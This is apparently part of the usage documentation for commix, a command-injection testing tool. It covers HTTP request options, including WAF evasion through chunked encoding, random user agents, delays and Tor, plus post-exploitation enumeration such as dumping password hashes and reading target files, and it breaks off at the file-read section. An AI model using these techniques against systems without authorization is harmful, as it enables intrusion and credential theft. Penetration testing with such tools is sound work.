These options configure the details of the HTTP request sent to the target, such as custom headers, cookies, authentication credentials, timeouts, proxy usage, and user agent strings. They enable tailoring the request to bypass security controls or fit specific scenarios.

### HTTP data
Option: `-d DATA,` `--data=DATA`

By default, commix uses the HTTP `GET` method to send requests. However, if you provide data using the `--data` option (which includes key-value pairs meant for the request body), commix automatically switches to using the `POST` method. This allows it to simulate form submissions or API interactions that rely on request bodies. 

It can be useful for:
- Sending the request as `POST` instead of `GET`, which may be necessary when targeting endpoints that only accept or process input through the request body. This approach also helps bypass certain server-side filters or access control rules that apply differently to `GET` and `POST` methods.
- Testing parameters from both the query string (`URL`) and the `POST` body for command injection vulnerabilities, ensuring that all possible entry points are evaluated.

> [!NOTE]
> - You can override the method explicitly using `--method` (if needed).
> - This approach is useful for testing forms, and APIs that expect `POST`ed data.
> - `JSON` and `XML` bodies are recognized whatever their shape, including a body holding a single parameter or a nested one, and are sent with the layout they were given: indentation, the spacing around separators and the whitespace between tags are all kept as provided.
> - A key that appears more than once in `JSON` data is reported, since only its last occurrence survives parsing.

```bash
python commix.py --url="http://www.target.com/vuln.php" --data="addr=1&name=test"
```

### `Host` HTTP header
Option: `--host=HOST`

This option is useful when testing virtual hosts or servers that rely on the `Host` header for routing requests. Setting a custom `Host` header helps target specific sites hosted on the same IP address or server.

> [!NOTE]
> - By default `Host` HTTP header is parsed from a provided target URL.
> - The `Host` HTTP header is tested if the `--level` is set to `3`.
> - Placing the `*` injection marker in the value tests this header on its own, whatever the
>   `--level` is, and leaves the other headers alone.

```bash
python commix.py --url="http://www.target.com/vuln.php" --host="example.local"
```

### `Referer` HTTP header
Option: `--referer=REFERER`

This option sets a custom `Referer` HTTP header to simulate requests originating from a specific page or domain. It can be useful for testing how the target handles requests based on their referral source or to bypass certain access restrictions.

> [!NOTE]
> - The `Referer` HTTP header is tested if the `--level` is set to `3`.
> - Placing the `*` injection marker in the value tests this header on its own, whatever the
>   `--level` is, and leaves the other headers alone.

```bash
python commix.py --url="http://www.target.com/vuln.php" --referer="https://google.com"
```

### `User-Agent` HTTP header
Option: `--user-agent`

This option specifies a custom User-Agent string to mimic different browsers, devices, or clients. It helps test how the target responds to various user agents and can be used to bypass User-Agent-based filters or restrictions.

By default, commix performs HTTP requests with the following `User-Agent` HTTP header value:
```
commix/vX.Y.devZZ (https://commixproject.com)
```

> [!NOTE]
> - The `User-Agent` HTTP header is tested if the `--level` is set to `3`.
> - Placing the `*` injection marker in the value tests this header on its own, whatever the
>   `--level` is, and leaves the other headers alone.

```bash
python commix.py --url="http://www.target.com/vuln.php" --user-agent="Mozilla/5.0"
```

### Use random `User-Agent` HTTP header
Switch: `--random-agent`

This option instructs commix to use a randomly selected `User-Agent` header from a built-in list of common browser and device signatures. 

It helps evade basic security mechanisms and filtering rules that:
- Block or throttle requests based on known scanner `User-Agent`s
- Apply stricter rules to suspected automated tools
- Serve different content or behavior depending on the perceived client

> [!NOTE]
> - Can be combined with `--header` or `--headers` for further customization of HTTP headers.
> - Useful in stealth assessments or when bypassing naive WAFs and CDN edge filters.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --random-agent
```

### Imitate a smartphone 
Switch: `--mobile`

This option sets the HTTP `User-Agent` header to mimic a smartphone or mobile device. It is useful for targeting mobile-specific application interfaces, content, or security behaviors that differ from desktop views. Some applications apply different validation or filtering rules to mobile clients, making this option essential when attempting to bypass device-specific protections or access mobile-only endpoints.

```bash  
python commix.py --url="http://www.target.com/vuln.php?addr=1" --mobile
```

### Set parameters splitting character
Option: `--param-del=PDEL`

This option lets you specify a custom delimiter character to split multiple parameters in HTTP requests. By default, commix expects parameters to be separated by the ampersand (`&`) character, which is standard in URL query strings and `POST` bodies. However, some applications or legacy systems may use alternative delimiters like semicolon (`;`) or others. Using this option ensures that commix correctly parses each parameter individually, allowing accurate injection testing on all supplied parameters regardless of the separator used.

```bash
python commix.py --url="http://www.target.com/vuln.php" --data="addr=foobar;id=1" --param-del=";"
```

### Set the encoding a parameter's value is carried in
Option: `--param-encoding=ENCODING`

Some applications carry a parameter's value written in something rather than as it stands - Base64 in an identifier, hex in a token - and decode it before the value reaches whatever runs it. This option says so, naming the encoding for the parameters that use one, or one encoding for every parameter tested. The value is read back as what it stands for, the payload goes into that, and the whole value is written out again the way it arrived - alphabet, padding and all - so what the target receives is a value it recognises.

> [!NOTE]
> - The encodings are `base64`, `base64-safe` (the URL and filename alphabet of RFC 4648, written without padding) and `hex`.
> - Where nothing is named, a value that is written in one of these is recognised on its own and you are asked whether to keep it that way.
> - A value that does not decode as the named encoding ends the run rather than being sent as something the target cannot read.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=MTI3LjAuMC4x" --param-encoding="addr=base64"
```

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=3132372e302e302e31" --param-encoding=hex
```

### Set custom `Cookie` header values
Option: `--cookie=COOKIE`

This option sets one or more custom cookie values to be included in the `Cookie` header of each request. It is particularly useful for maintaining authenticated sessions, simulating specific user roles or states, or reproducing application behavior under specific conditions. This allows commix to access and test parts of the application that are otherwise restricted to logged-in or session-specific users.

> [!NOTE]
> - The cookie string should follow the standard format: `key1=value1; key2=value2`.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --cookie="key1=value1; key2=value2"
```

### Load cookies from a file
Option: `--load-cookies=LOAD_COOKIES`

This option reads the cookies of a file written in the Netscape/wget format, the one browsers and tools such as `wget` or `curl` export, and sends them with every request. It saves copying an authenticated session into `--cookie` by hand, which is error prone for a session made of several cookies.

Lines beginning with `#` are treated as comments, apart from the `#HttpOnly_` prefix, which marks a cookie the browser keeps from scripts and says nothing about whether it should be sent.

> [!NOTE]
> - The cookies are read once, when the scan starts. Use `--live-cookies` for a session that is refreshed while the scan runs.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --load-cookies="cookies.txt"
```

### Load up-to-date cookies from a file
Option: `--live-cookies=LIVE_COOKIES`

This option reads the cookies afresh before every request, from a file that something else keeps up to date - a browser extension, or a script that logs in again when the session expires. It is what keeps a long scan alive against an application that rotates or times out its session, where a value provided once with `--cookie` would stop being accepted partway through.

The file may hold either the `Cookie` header as it would be sent, with or without the `Cookie:` prefix, or the same Netscape/wget format that `--load-cookies` reads.

> [!NOTE]
> - A file that is missing or still empty is waited for, since whatever writes it may be logging back in.
> - Where both this and `--load-cookies` are given, this one is used, as it is read again anyway.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --live-cookies="live_cookies.txt"
```

### Set cookies splitting character
Option: `--cookie-del=CDEL`

This option allows you to specify a custom delimiter character to separate multiple cookies in the `Cookie` header. By default, cookies are split using the semicolon (`;`) character. However, in certain applications or testing environments - such as those using custom parsing logic or non-standard formatting - using an alternative delimiter (e.g., `|` or `,`) may be necessary to ensure proper recognition and injection of individual cookie values.This is particularly useful when working with intercepted or reconstructed HTTP traffic that deviates from conventional formatting, or when fuzzing cookie-based injection points.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --cookie-del="|"
```

### Force `HTTP/1.0` protocol

Switch: `--http1.0`

This option forces commix to send all outgoing requests using the legacy `HTTP/1.0` protocol instead of the default `HTTP/1.1`.

> [!NOTE]
> - Useful for interacting with legacy servers, troubleshooting protocol-specific issues, or working around situations where newer HTTP versions may be unstable or unsupported.
> - `HTTP/1.0` protocol does **not keep connections open by default**, so each request typically opens a new TCP connection. This can add extra overhead and slightly impact performance compared to `HTTP/1.1`, which reuses connections for faster communication.
> - **Warning:** Servers that require `HTTP/1.1` or `HTTP/2` may reject `HTTP/1.0` requests or behave unexpectedly.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --http1.0
```

### Set extra HTTP header (single)
Option: `-H HEADER`, `--header=HEADER`

This option adds a single custom HTTP header to all HTTP requests sent by commix. It is useful for scenarios where a specific header is required - such as authentication, session identification, client emulation, or routing logic. The header is included exactly as provided and must follow the standard `Header-Name: value` format. This option is designed for situations where only one extra header is needed. 

> [!NOTE]
> - To add multiple headers, use the `--headers=HEADERS` option, which supports a newline-separated list.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --header="X-Forwarded-For: 127.0.0.1"
```

### Set extra HTTP headers (bulk)
Option: `--headers=HEADERS`

This option allows you to define multiple custom HTTP headers simultaneously by passing them as a single string, with each header separated by a newline character (`\n`). All specified headers will be included in every HTTP request sent by commix. This feature is particularly useful when testing scenarios require multiple headers for authentication, user simulation, proxy routing, or to meet specific application requirements. Ensure that each header follows the `Header-Name: value` format and that newline separation is correctly handled by your shell or scripting environment.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" \
--headers="Accept-Language: en-US\nUser-Agent: CustomAgent/1.0\nCache-Control: no-cache"
```

### Route all traffic through specified `HTTP` proxy
Option: `--proxy=PROXY`

This option routes all HTTP requests sent by commix through a specified `HTTP` proxy server. An `HTTP` proxy acts as an intermediary between your tool and the target server, forwarding requests and responses. Using an `HTTP` proxy can help you anonymize your traffic by hiding your original IP address, capture and log request/response data for analysis, or bypass network restrictions such as firewalls or IP-based blocking. The proxy address should include the scheme and the port number (e.g., `http://127.0.0.1:8080`).

> [!NOTE]
> - Currently, this option provides native support for `HTTP` proxies only and does not support `SOCKS4`, `SOCKS5`, or other proxy protocols out of the box. If you need to use a `SOCKS` proxy, or want to bridge a `SOCKS` proxy with an `HTTP` proxy (e.g., for traffic inspection or compatibility purposes), refer to the relevant usage sections in the documentation [[1]](https://github.com/commixproject/commix/wiki/Usage#using-socks-proxies), [[2]](https://github.com/commixproject/commix/wiki/Usage/#bridging-socks-with-http-proxy-for-traffic-inspection).

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --proxy="http://127.0.0.1:8080"
```

### Enable sending requests over Tor
Switch: `--tor`

This option enables commix to route its HTTP requests through the Tor network, effectively concealing your real IP address and enhancing privacy during exploitation or testing. By anonymizing your traffic, it helps protect your identity and reduces the risk of detection or tracking by target systems.

> [!NOTE]
> - This option requires Tor service to be running.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --tor 
```

### Specify Tor proxy port
Option: `--tor-port=TOR_PORT`

This option allows you to override the default port used for Tor connections. It is particularly useful when your Tor service is configured to listen on a non-standard or custom port, ensuring that commix can correctly connect and route traffic through the Tor network without connectivity issues.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --tor --tor-port=9050
```

### Set the Tor proxy type
Option: `--tor-type=TYPE`

This option says what kind of proxy the local Tor service is reached through: `HTTP`, `SOCKS4` or `SOCKS5`.

> [!NOTE]
> - Tor's own default is SOCKS5 on port 9050, which is what commix uses unless told otherwise.
> - A type given here settles how `--tor-port` is understood, so the two are usually given together.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --tor --tor-type=SOCKS5
```

### Check that traffic goes through Tor
Switch: `--check-tor`

This switch asks a Tor-aware page whether the request arrived over the Tor network, and ends the run if it did not. Given without `--tor`, it answers the same question about whatever proxy is in use.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --tor --check-tor
```

### Specify login page URL 
Option: `--auth-url=AUTH_URL`

Specify the full URL of the login page to enable automated authentication before the exploitation process begins. This feature allows commix to handle authenticated sessions by automatically submitting the necessary login credentials, simulating a real user login. Upon successful authentication, commix captures and stores the relevant session data - such as access tokens, session cookies, or headers - which it then reuses throughout the scan to maintain an authenticated context. This option is particularly useful for targeting applications that restrict access to injection points behind a login wall.

> [!NOTE]
> - Use this in combination with `--auth-data`, to fully configure the login process.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" \
--auth-data="user=admin&pass=1234" \
--auth-url="http://www.target.com/login.php"
```

### Specify authentication data
Option: `--auth-data=AUTH_DATA`

This option specifies the authentication data to submit during the login process when interacting with targets that require user authentication. It typically consists of URL-encoded key-value pairs - such as a username and password - that are submitted as part of a `POST` request to the login form. This is essential for testing authenticated areas of an application, where session-based access is required to reach potential injection points.

> [!NOTE]
> - Combine with `--auth-url` to specify the login form’s URL.
> - Use `--cookie` to manually manage session persistence, if needed.
> - Some forms may use hidden tokens or CSRF protection; consider scripting or manual login capture if necessary.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" \
--auth-data="user=admin&pass=1234" \
--auth-url="http://www.target.com/login.php"
```

### Specify HTTP authentication type
Option: `--auth-type=AUTH_TYPE`

Specify the HTTP authentication scheme to use when accessing the target application. This option allows commix to handle protected resources that require HTTP-level authentication by automatically including the appropriate `Authorization` headers in each request. It is essential for exploiting targets that enforce access control via HTTP auth mechanisms.

**Αuthentication types:**
- `Basic`: Sends credentials encoded in `Base64` within the `Authorization` header.
- `Digest`: Uses a challenge-response mechanism for improved security over `Basic`.
- `Bearer`: Sends a token (such as a `JWT`) in the `Authorization` header for token-based authentication.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1"  \
--auth-type="basic"  \
--auth-cred="username:password"
```

### Set HTTP authentication credentials
Option: `--auth-cred=AUTH_CREDENTIALS`

This option allows you to supply credentials for HTTP authentication in the format `username:password`. These credentials are used to authenticate against web servers that protect resources using supported HTTP authentication schemes such as `Basic` or `Digest` authentication. This is particularly useful when testing applications or endpoints that require access control at the HTTP level (e.g., `.htaccess`-protected directories).

> [!NOTE]
> - Use quotes if your password includes special characters.
> - Avoid using this option on shared systems or leaving it in shell history; use tools like `history -d` to remove sensitive entries.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --auth-cred="admin:password"
```

### Set HTTP status code(s) to abort
Option: `--abort-code=ABORT_CODES`

This option specifies a comma-separated list of HTTP status codes that, if encountered during the scanning or exploitation process, will cause commix to immediately terminate execution. It is useful for preventing further interaction with the target when specific server-side errors, redirects, or access denials are encountered.

> [!NOTE]
> - By configuring this option, users can avoid triggering rate-limiting mechanisms, intrusion detection systems, or simply halt the scan upon detecting conditions that indicate failure or unintended behavior.
> - Use this option proactively when testing production environments or sensitive systems.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --abort-code="401,403"
```

### Set HTTP status code(s) to ignore
Option: `--ignore-code=IGNORE_CODES`

This option specifies a comma-separated list of HTTP status codes that commix should treat as non-fatal during scanning. When any of the specified status codes are encountered in server responses, commix will not interpret them as errors and will continue scanning normally. This is particularly useful when targeting applications that return unconventional status codes (e.g., `404` or `403`) as part of their normal behavior - even when injection points are accessible. 

It can be useful for:
- Bypassing soft-blocking or decoy responses.
- Testing applications with custom error-handling logic.
- Handling scenarios where valid responses are misrepresented by unusual status codes.

Only the codes given here are ignored. A code met during the scan is reported once, so the same warning is not repeated for every request, but it is not added to this list: an error seen in passing does not become one commix was asked to overlook.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --ignore-code="404,403"
```

### Force HTTPS usage
Switch: `--force-ssl`

This option forces commix to use HTTPS for all requests, regardless of whether the provided target URL begins with `http://`. When enabled, commix will automatically upgrade all connections to use SSL/TLS, ensuring that communication with the target server is encrypted.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --force-ssl
```

### Use chunked transfer encoding
Switch: `--chunked`

This option sends the POST data as an HTTP chunked transfer encoded body, splitting it into small chunks of random size, each carrying a random chunk extension. The chunks are chosen so that no single one of them holds a whole command or shell operator, and the request carries no `Content-Length` header.

Because the target puts the chunks back together before the application ever sees them, the data that reaches it is exactly what would have been sent otherwise. Only the way it travels changes, which makes this useful against a filter that inspects the body as one piece, or that skips a body whose length it was not told in advance.

> [!NOTE]
> - This option requires POST data, provided with `--data` or through a request file.
> - Persistent (Keep-Alive) connections are turned off while it is used, as they cannot carry a chunked body.

```bash
python commix.py --url="http://www.target.com/vuln.php" --data="addr=1" --chunked
```

### Load a proxy list from a file
Option: `--proxy-file=FILE`

This option reads a list of proxies, one per line, and sends the run's requests through them instead of through a single proxy. Each line takes the same form as `--proxy` accepts, credentials included.

> [!NOTE]
> - How often the proxy changes is set with `--proxy-freq`.
> - A proxy that cannot be reached is dropped from the list for the rest of the run.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --proxy-file="/tmp/proxies.txt"
```

### Set how often the proxy changes
Option: `--proxy-freq=NUM`

This option sets how many requests are sent through one proxy from the list given with `--proxy-file` before the next one is used.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --proxy-file="/tmp/proxies.txt" --proxy-freq=10
```

### Set proxy authentication credentials
Option: `--proxy-cred=NAME:PASSWORD`

This option gives the credentials a proxy asks for, for a proxy named with `--proxy` that carries none of its own.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --proxy="http://127.0.0.1:8080" --proxy-cred="admin:password"
```

### Ignore system proxy settings
Switch: `--ignore-proxy`

This option ignores any system or environment proxy settings and connects directly to the target server. It ensures that commix bypasses all configured proxies, establishing a direct network connection.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --ignore-proxy
```

### Ignore HTTP redirects during scanning
Switch: `--ignore-redirects`

This option disables automatic following of HTTP redirects during the scanning process. When enabled, commix will stop after receiving redirect responses (such as HTTP `3xx` status codes) instead of automatically following the `Location` header to the next URL.

> [!NOTE]
> - By default, commix follows redirects to ensure seamless scanning through multi-step workflows.
> - Use this option to gain finer control over response analysis and scanning logic.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --ignore-redirects
```

### Ignore connection timeouts
Switch: `--ignore-timeouts`

A request that does not answer in time ordinarily counts against the run and, often enough, ends it. This switch skips such a request instead and carries on, which suits a target that answers slowly or unevenly rather than one that is unreachable.

> [!NOTE]
> - How many requests were dropped this way is said once, at the end of the run.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --ignore-timeouts
```

### Randomly change the value of given parameters
Option: `--randomize=PARAMS`

This option gives a fresh random value to the named parameters on every request, which is what a target expects of an identifier, a nonce or a counter it will not accept twice. The value keeps the shape of the one it replaces: a number stays a number of the same length, a word stays a word.

> [!IMPORTANT]
> - A randomized parameter is never itself tested, since a payload placed in it would be rewritten by the next request.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --randomize="req_id"
```

### Retry a request on matching content
Option: `--retry-on=REGEXP`

This option names what an unusable answer looks like, as a regular expression. A response matching it is not read as a result: the request is sent again, up to the number of retries the run allows.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --retry-on="try again later"
```

### Process the request on its way out, and the response on its way back
Options: `--preprocess=SCRIPT`, `--postprocess=SCRIPT`

A tamper script is handed the payload and hands one back, which is the right shape for what is done *to* a payload and the wrong one for everything done *around* it. These two options cover the rest: `--preprocess` is given the whole request before it is sent, and `--postprocess` is given the whole answer before anything reads it.

Each option takes one or more `.py` files, by comma. A preprocess script defines `preprocess(req)` and is handed the request object itself - so it can change the URL, the body and the headers together. A postprocess script defines `postprocess(page, headers, code)` and returns the three of them.

**`--preprocess` — signing, checksums, envelopes on the way out.** The script runs last, after everything commix does to the request, so what it is handed is the request as commix would otherwise have sent it - which is what makes signing it again possible:

```python
import hashlib

def preprocess(req):
    body = req.data or b""
    req.add_unredirected_header("X-Body-Sha256", hashlib.sha256(body).hexdigest())
```

```bash
python commix.py --url="http://www.target.com/vuln.php" --data="addr=1" --preprocess=sign.py
```

**`--postprocess` — unwrapping what the answer arrives in.** The script runs before anything reads the response, and what it returns is what the whole run works from: the page every check compares, and the body every part of commix reads. So an answer unwrapped here is unwrapped for detection and for the extracted output alike, not merely where it is printed.

That matters when the wrapper is what hides the result. A target that returns its command output base64-encoded inside a JSON envelope is reported as not injectable, because commix cannot find anything of its own in that. Decoded first, the same target is found:

```python
import base64, json

def postprocess(page, headers, code):
    try:
        wrapped = json.loads(page)
        return base64.b64decode(wrapped["b64"]).decode("utf-8", "replace"), headers, code
    except Exception:
        return page, headers, code
```

```bash
python commix.py --url="http://www.target.com/api?addr=1" --postprocess=unwrap.py
```

> [!NOTE]
> - The scripts are read and checked before the first target is touched, so one that does not exist, is not a `.py` file, or does not define the function it has to, is reported straight away rather than mid-run.
> - A script that raises is reported by name along with what it raised, rather than as a traceback.
> - `headers` may be returned as a plain dictionary; it is turned back into headers for whatever reads them afterwards. A `page` returned as bytes is decoded.
> - These run for every request the run makes, including the ones sent before any payload - so a script has to cope with an ordinary response as well as an injected one.

### Visit a safe URL during testing
Option: `--safe-url=URL`

A target that logs out, locks an account or expires a token after so many odd-looking requests sees an ordinary one in between them when this option is given. The URL named here is visited every so many requests, and nothing is read from it.

> [!NOTE]
> - How often it is visited is set with `--safe-freq`.
> - Where the safe request needs a body, use `--safe-post`; where it needs more than that, `--safe-req`.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --safe-url="http://www.target.com/index.php" --safe-freq=5
```

### Send POST data to the safe URL
Option: `--safe-post=DATA`

This option gives the body sent to the URL named with `--safe-url`, for a page that keeps a session alive only when it is posted to.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --safe-url="http://www.target.com/login.php" --safe-post="user=admin&pass=admin" --safe-freq=5
```

### Load the safe request from a file
Option: `--safe-req=FILE`

This option does what `--safe-url` does, for a safe request that cannot be written as a URL and a body alone. The file holds a raw HTTP request of the kind a proxy writes out.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --safe-req="/tmp/safe.txt" --safe-freq=5
```

### Set how often the safe URL is visited
Option: `--safe-freq=NUM`

This option sets how many of the run's own requests are sent between visits to the safe URL.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --safe-url="http://www.target.com/index.php" --safe-freq=5
```

### Set the parameter holding the anti-CSRF token
Option: `--csrf-token=PARAM`

A target that checks an anti-CSRF token rejects every payload before it reaches a shell, and the rejection looks exactly like a parameter that is not injectable. This option names the parameter the token travels in: the token is fetched again before each request and written into the one about to be sent, wherever that parameter lives - the query string, the body, a header of its own, or the cookie.

> [!NOTE]
> - Where the option is not given, a parameter whose name looks like a token's is noticed and offered.
> - The page the token is read from is the target itself unless `--csrf-url` says otherwise.

```bash
python commix.py --url="http://www.target.com/vuln.php" --data="addr=1&user_token=aaaa" --csrf-token="user_token"
```

### Set the page the anti-CSRF token is read from
Option: `--csrf-url=URL`

This option names the page visited to pick up a fresh anti-CSRF token, for a target that hands it out somewhere other than the page under test.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --csrf-token="user_token" --csrf-url="http://www.target.com/token.php"
```

### Set the method used for the anti-CSRF token page
Option: `--csrf-method=METHOD`

This option sets the HTTP method used when visiting the page named with `--csrf-url`, for a token that is handed out only in answer to something other than a `GET`.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --csrf-token="user_token" --csrf-url="http://www.target.com/token.php" --csrf-method=POST
```

### Set the data sent to the anti-CSRF token page
Option: `--csrf-data=DATA`

This option gives the body sent to the page named with `--csrf-url`, for a token handed out only when something is posted to it.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --csrf-token="user_token" --csrf-url="http://www.target.com/token.php" --csrf-method=POST --csrf-data="fetch=1"
```

### Set the retries for anti-CSRF token retrieval
Option: `--csrf-retries=NUM`

This option sets how many times the token page is asked again when no token can be found on it. The default is `0`, which asks once.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --csrf-token="user_token" --csrf-retries=3
```

### Skip URL encoding of payload data
Switch: `--skip-urlencode`

Payload data is percent-encoded before it is sent, so that the characters a shell needs survive the carrier they travel in. This switch sends it as it stands, which suits a target that reads the value without decoding it first.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --skip-urlencode
```

### Skip safe encoding of payload data for SOAP/XML
Switch: `--skip-xmlencode`

Payload data placed in a SOAP or XML body is encoded for the document, so that a character the payload needs does not end the element it sits in. This switch sends it as it stands, for a target that reads the body as text rather than as a document.

```bash
python commix.py --url="http://www.target.com/vuln.php" --data="<?xml version=\"1.0\"?><root><addr>1</addr></root>" --skip-xmlencode
```

### Set connection timeout
Option: `--timeout=SECONDS`

This option sets the maximum time in seconds, that commix will wait for a response from the server before timing out. By default, the timeout is set to `30` seconds. Setting this appropriately ensures commix does not hang indefinitely or abort too early due to minor delays in the server response. 

It can be useful when dealing with:
- Slow or high-latency servers: Increase the timeout to prevent premature connection termination.
- Unresponsive or rate-limited targets: Fine-tune the timeout to balance scan reliability and speed.
- Burp Suite or proxy delays: Accommodate additional processing time when routing through intercepting proxies.

> [!NOTE]
> - Short timeouts may cause false negatives on slow or heavily loaded servers. Adjust accordingly.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --timeout=10
```

### Set number of retry failed connection attempts
Option: `--retries=NUM`

This option sets the maximum number of times commix will retry a failed connection attempt (default is `3`). Each retry is triggered only after a connection failure, not on normal timeouts. This feature helps improve scan resilience without restarting the entire process.

It can be useful with:
- Intermittent connectivity.
- Unstable or rate-limited web servers.
- Proxies that occasionally drop connections.

Where several targets are being tested at once, with `-m`, `-l` or piped `stdin`, a target that does not answer is tried once rather than three times, so that one unreachable host does not hold up the others. Providing this option keeps the number given here for every target.

> [!NOTE]
> - Use in combination with `--timeout` to fine-tune network robustness.
> - Higher retry counts increase reliability but may slow down scanning on consistently failing hosts.
> - Setting `--retries=0` disables retrying entirely, which is useful for quick scans against stable targets.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --retries=5
```

### Set delay between HTTP requests
Option: `--delay=SECONDS`

This option adds a specified delay in seconds, between each HTTP request sent during the scanning process. Introducing this delay slows down the testing pace, helping to reduce the risk of triggering rate-limiting mechanisms, Web Application Firewalls (WAFs), or other security mechanisms. By pacing requests more discreetly, this option helps evade automated defenses and makes the scan less likely to be detected or blocked.

A delay set here is the pace the scan starts at, not the only one it keeps to. Where the target begins answering as though it has had enough - `429 Too Many Requests` and the other codes sent when a request is turned away - commix waits longer of its own accord, doubling what it waits up to eight seconds and saying so each time. Once the target answers normally again, the added wait is given back a second at a time, so a scan that provoked one burst does not stay slow for the rest of its run. This matters where a rate limit would otherwise be met with a parameter reported as not injectable, when the requests were simply being turned away.

> [!NOTE]
> - Increasing delay improves stealth but prolongs scan duration.
> - Use a delay suitable to the target’s security posture and response times.
> - The added wait stops changing once a time-related technique needs it, since those techniques measure the very delay it would alter.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --delay=2 
```

### Add random variation to the delay between requests
Option: `--jitter=SECONDS`

This option adds a different fraction of a second to every delay set with `--delay`, so that the requests do not arrive at an even, machine-like pace.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --delay=1 --jitter=0.5
```

### Ignore `Set-Cookie` headers
Switch: `--drop-set-cookie`

This option tells commix to ignore all `Set-Cookie` headers sent by the server in HTTP responses. This is particularly useful when testing applications that issue new or modified cookies per request or when attempting to replay consistent behavior in session-dependent workflows. By doing so, it prevents automatic updates to the current session’s cookies.

It can be useful for:
- Maintaining a stable session throughout the scan
- Preventing forced logouts or user role changes triggered by cookie rotation
- Bypassing anti-bot protections that rely on dynamic session identifiers

> [!NOTE]
> - Combine with manually specified cookies (`--cookie`) for fixed-session testing.
> - Disabling cookie updates can reduce server-side anomalies during injection testing.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --drop-set-cookie
```

---

# Enumeration options

Enumeration options are used to collect detailed information about the target system’s operating system and environment after successfully exploiting a command injection vulnerability.

### Retrieve all available target information
Switch: `--all`

Retrieve all possible information from the target, including users, privileges, hostname, operating system, and more. This option runs multiple enumeration checks to provide a comprehensive overview of the compromised system.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --all 
```

### Retrieve current username
Switch: `--current-user`

This option retrieves all possible information from the target, including users, privileges, hostname, operating system, and more. It performs multiple enumeration checks to provide a comprehensive overview of the compromised system, aiding in thorough post-exploitation analysis.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --current-user
```

### Retrieve hostname
Switch: `--hostname`

This option retrieves the hostname of the target system to identify the machine within a network environment or domain. It helps in mapping the target’s network context and understanding its role or location.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --hostname
```

### Check if current user has root privileges
Switch: `--is-root`

This option checks if the current user has root privileges on Unix/Linux systems, which indicates full system control.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --is-root
```

### Check if current user has administrative privileges
Switch: `--is-admin`

This option checks if the current user has administrative privileges on Windows systems, important for privilege escalation assessment.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --is-admin 
```

### Retrieve detailed system information
Switch: `--sys-info`

This option retrieves detailed system information such as operating system version, kernel details, environment variables, and system architecture.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --sys-info
```

### Retrieve a list of user accounts
Switch: `--users`

This option retrieves a list of user accounts configured on the target system, useful for further enumeration or password attacks.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --users 
```

### Attempt to retrieve password hashes
Switch: `--passwords`

This option attempts to retrieve password hashes from the target system for offline cracking or analysis.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --passwords 
```

### Retrieve detailed privilege information
Switch: `--privileges`

This option retrieves detailed privilege information of the current user or other users on the target system.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --privileges 
```

### Retrieve installed PowerShell version 
Switch: `--ps-version`

This option retrieves the installed PowerShell version on Windows targets, which helps in selecting compatible post-exploitation modules or scripts.

> [!NOTE]
> - If the version cannot be read back, commix reports that it failed to identify it and asks whether
>   to continue, rather than reporting an empty version. Payloads that rely on PowerShell are likely
>   to fail against that target.

```bash
python commix.py --url="http://www.target.com/vuln.php?addr=1" --ps-version 
```

---

# File Access options

### Read and display contents of a target file
Option: `--file-read=FILE`

This option allows you to retrieve and read files from the target system, which can be invaluable for extracting sensitive information such as configuration files, password lists, logs, or other critical data during an assessment.

> [!NOTE]
> - Ensure you have explicit permission and legal authorization before accessing or reading any files on a target system.
> - Unauthorized file access is illegal and may lead to severe legal consequences.

```bash
